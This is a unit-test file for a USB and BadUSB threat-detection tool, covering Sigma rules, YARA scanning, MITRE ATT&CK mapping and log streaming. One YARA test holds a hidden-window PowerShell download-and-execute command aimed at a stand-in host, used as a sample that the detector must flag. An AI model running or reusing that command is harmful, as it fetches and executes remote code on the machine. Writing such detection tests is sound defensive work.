"""Phase 3 Unit Tests — Threat Detection & Intelligence Integration.

Covers:
  - SigmaParser: parsing rules from YAML text, loading builtins
  - SigmaEvaluator: evaluating rules against EventRecord lists, condition logic
  - YaraEngine: byte and file scanning for DuckyScript and BadUSB artifacts
  - mitre_mapping: auto_map_findings and generate_attack_navigator_layer
  - log_streaming: RFC 5424 SyslogFormatter, WebhookFormatter, LogStreamer, AlertManager
  - PortWatchService Phase 3 methods integration
"""
from __future__ import annotations

import json
from pathlib import Path

import pytest

from portwatch.log_streaming import (
    AlertManager,
    LogEvent,
    LogStreamer,
    StreamConfig,
    StreamTarget,
    SyslogFormatter,
    WebhookFormatter,
)
from portwatch.mitre_mapping import (
    TECHNIQUE_DETAILS,
    auto_map_findings,
    generate_attack_navigator_layer,
)
from portwatch.models import (
    ConfidenceLevel,
    EventRecord,
    Finding,
    FindingType,
    RiskLevel,
    USBDevice,
)
from portwatch.sigma_engine import (
    SigmaEvaluator,
    SigmaMatchResult,
    SigmaParser,
    SigmaRule,
)
from portwatch.yara_engine import YaraEngine, YaraMatchResult


# ===========================================================================
# Sigma Engine Tests
# ===========================================================================

class TestSigmaEngine:
    SAMPLE_RULE_YAML = """
title: Test USB Insertion Rule
id: test-sigma-001
status: stable
level: high
description: Test detection of USB event 20001
logsource:
    product: windows
    service: system
detection:
    selection:
        event_id: 20001
    keywords:
        - USB
    condition: selection and keywords
tags:
    - attack.initial_access
    - attack.t1200
"""

    def test_parse_rule_success(self):
        parser = SigmaParser()
        rule = parser.parse_rule(self.SAMPLE_RULE_YAML)
        assert isinstance(rule, SigmaRule)
        assert rule.id == "test-sigma-001"
        assert rule.title == "Test USB Insertion Rule"
        assert rule.level == "high"
        assert "attack.t1200" in rule.tags

    def test_load_builtins(self):
        parser = SigmaParser()
        rules = parser.load_builtins()
        assert len(rules) >= 3
        rule_ids = [r.id for r in rules]
        assert "pw-sigma-usb-pnp-001" in rule_ids

    def test_evaluate_rule_matching(self):
        parser = SigmaParser()
        evaluator = SigmaEvaluator()
        rule = parser.parse_rule(self.SAMPLE_RULE_YAML)

        matched_event = EventRecord(
            event_id=20001,
            log_name="System",
            source="Microsoft-Windows-UserPnp",
            level="Information",
            time_created="2026-11-08T12:00:00",
            message="USB device connected: VID_046D&PID_C52B",
        )
        unmatched_event = EventRecord(
            event_id=7036,
            log_name="System",
            source="Service Control Manager",
            level="Information",
            time_created="2026-11-08T12:01:00",
            message="The Windows Update service entered the running state.",
        )

        res = evaluator.evaluate(rule, [matched_event, unmatched_event])
        assert isinstance(res, SigmaMatchResult)
        assert res.match_count == 1
        assert 20001 in res.matched_events

    def test_evaluate_all_returns_only_matches(self):
        parser = SigmaParser()
        evaluator = SigmaEvaluator()
        rules = parser.load_builtins()

        event = EventRecord(
            event_id=400,
            log_name="System",
            source="Microsoft-Windows-Kernel-PnP",
            level="Information",
            time_created="2026-11-08T12:00:00",
            message="USBSTOR\\Disk&Ven_SanDisk Device connected",
        )
        matches = evaluator.evaluate_all(rules, [event])
        assert len(matches) >= 1
        assert any(m.rule_id == "pw-sigma-usb-storage-002" for m in matches)


# ===========================================================================
# YARA Inspection Engine Tests
# ===========================================================================

class TestYaraEngine:
    def test_detect_duckyscript_payload(self):
        engine = YaraEngine()
        payload = b"REM Test Payload\nDELAY 500\nGUI r\nDELAY 200\nSTRING notepad.exe\nENTER\n"
        matches = engine.scan_bytes(payload)
        assert len(matches) > 0
        rule_names = [m.rule_name for m in matches]
        assert "BadUSB_DuckyScript_Execution" in rule_names

    def test_detect_powershell_download_c2(self):
        engine = YaraEngine()
        payload = b"powershell -windowstyle hidden IEX (New-Object Net.WebClient).DownloadString('http://evil.com/a.ps1')"
        matches = engine.scan_bytes(payload)
        rule_names = [m.rule_name for m in matches]
        assert "BadUSB_Powershell_DownloadExecute" in rule_names

    def test_clean_file_no_matches(self, tmp_path: Path):
        engine = YaraEngine()
        clean_file = tmp_path / "normal_text.txt"
        clean_file.write_text("This is an innocent documentation file.", encoding="utf-8")
        matches = engine.scan_file(clean_file)
        assert len(matches) == 0


# ===========================================================================
# MITRE ATT&CK Mapping & Threat Intelligence Tests
# ===========================================================================

class TestMitreMapping:
    def test_technique_details_coverage(self):
        assert "T1200" in TECHNIQUE_DETAILS
        assert "T1091" in TECHNIQUE_DETAILS
        assert TECHNIQUE_DETAILS["T1200"]["technique_name"] == "Hardware Additions"

    def test_auto_map_findings(self):
        finding = Finding(
            module="hid_assessment",
            title="Composite HID and Storage Device",
            description="BadUSB implant pattern",
            risk_level=RiskLevel.HIGH,
            confidence=ConfidenceLevel.LIKELY,
            mitre_techniques=["T1200 (Hardware Additions)", "T1091 (Removable Media)"],
        )
        mappings = auto_map_findings([finding])
        assert len(mappings) == 2
        tech_ids = [m["technique_id"] for m in mappings]
        assert "T1200" in tech_ids
        assert "T1091" in tech_ids
        assert mappings[0]["finding_title"] == "Composite HID and Storage Device"

    def test_generate_attack_navigator_layer(self):
        finding = Finding(
            module="hid_assessment",
            title="Keystroke Injector",
            description="High velocity keyboard injection",
            risk_level=RiskLevel.CRITICAL,
            confidence=ConfidenceLevel.CONFIRMED,
            mitre_techniques=["T1200", "T1056.001"],
        )
        layer = generate_attack_navigator_layer([finding], layer_name="Test Layer")
        assert layer["name"] == "Test Layer"
        assert layer["domain"] == "enterprise-attack"
        assert len(layer["techniques"]) == 2
        # Critical should give score 100.0
        scores = {t["techniqueID"]: t["score"] for t in layer["techniques"]}
        assert scores["T1200"] == 100.0


# ===========================================================================
# Log Streaming (Syslog / Webhook) Tests
# ===========================================================================

class TestLogStreaming:
    def test_syslog_rfc5424_formatter(self):
        ev = LogEvent(
            timestamp="2026-11-08T12:00:00Z",
            source_module="hid_assessment",
            severity=RiskLevel.HIGH,
            title="Malicious Keystroke Injector",
            message="Unregistered MCU enumerating as keyboard",
        )
        raw_msg = SyslogFormatter.format_rfc5424(ev, facility=1, hostname="testbox")
        decoded = raw_msg.decode("utf-8")
        # Facility 1 * 8 + High(3) = PRI 11
        assert decoded.startswith("<11>1")
        assert "PortWatch" in decoded
        assert "testbox" in decoded
        assert "Malicious Keystroke Injector" in decoded

    def test_webhook_json_formatter(self):
        ev = LogEvent(
            timestamp="2026-11-08T12:00:00Z",
            source_module="usb_recon",
            severity=RiskLevel.MEDIUM,
            title="New Device Connected",
            message="Device VID_303A observed",
            metadata={"vid": "303A"},
        )
        payload = WebhookFormatter.format_json(ev)
        assert payload["application"] == "PortWatch"
        assert payload["severity"] == "Medium"
        assert payload["metadata"]["vid"] == "303A"

    def test_alert_manager_broadcast(self):
        config = StreamConfig(target_type=StreamTarget.SYSLOG_UDP, host="127.0.0.1", port=9999)
        streamer = LogStreamer(config)
        mgr = AlertManager([streamer])

        finding = Finding(
            module="hid_assessment",
            title="Test Alert",
            description="Test description",
            risk_level=RiskLevel.LOW,
            confidence=ConfidenceLevel.POSSIBLE,
        )
        # Should not raise exception even if socket not listening
        mgr.alert_finding(finding)
        streamer.flush(timeout=0.5)
        streamer.close()


# ===========================================================================
# PortWatchService Phase 3 Methods Integration Tests
# ===========================================================================

class TestServicePhase3:
    @pytest.fixture
    def service(self):
        from portwatch.service import PortWatchService
        return PortWatchService(use_mock=True, engagement_name="Phase 3 Verification")

    def test_service_evaluate_sigma_rules(self, service):
        service.run_event_investigation(use_mock=True)
        matches = service.evaluate_sigma_rules()
        assert isinstance(matches, list)

    def test_service_scan_artifacts_yara(self, service):
        payload = b"STRING test payload\nDELAY 100\nENTER\n"
        matches = service.scan_artifacts_yara(payload)
        assert isinstance(matches, list)
        assert any(m.rule_name == "BadUSB_DuckyScript_Execution" for m in matches)

    def test_service_mitre_and_navigator(self, service, tmp_path: Path):
        service.run_usb_recon(use_mock=True)
        service.run_hid_assessment()
        mappings = service.get_mitre_mapping()
        assert isinstance(mappings, list)

        nav_file = tmp_path / "navigator_layer.json"
        layer = service.export_attack_navigator_layer(output_path=nav_file)
        assert nav_file.exists()
        assert layer["domain"] == "enterprise-attack"
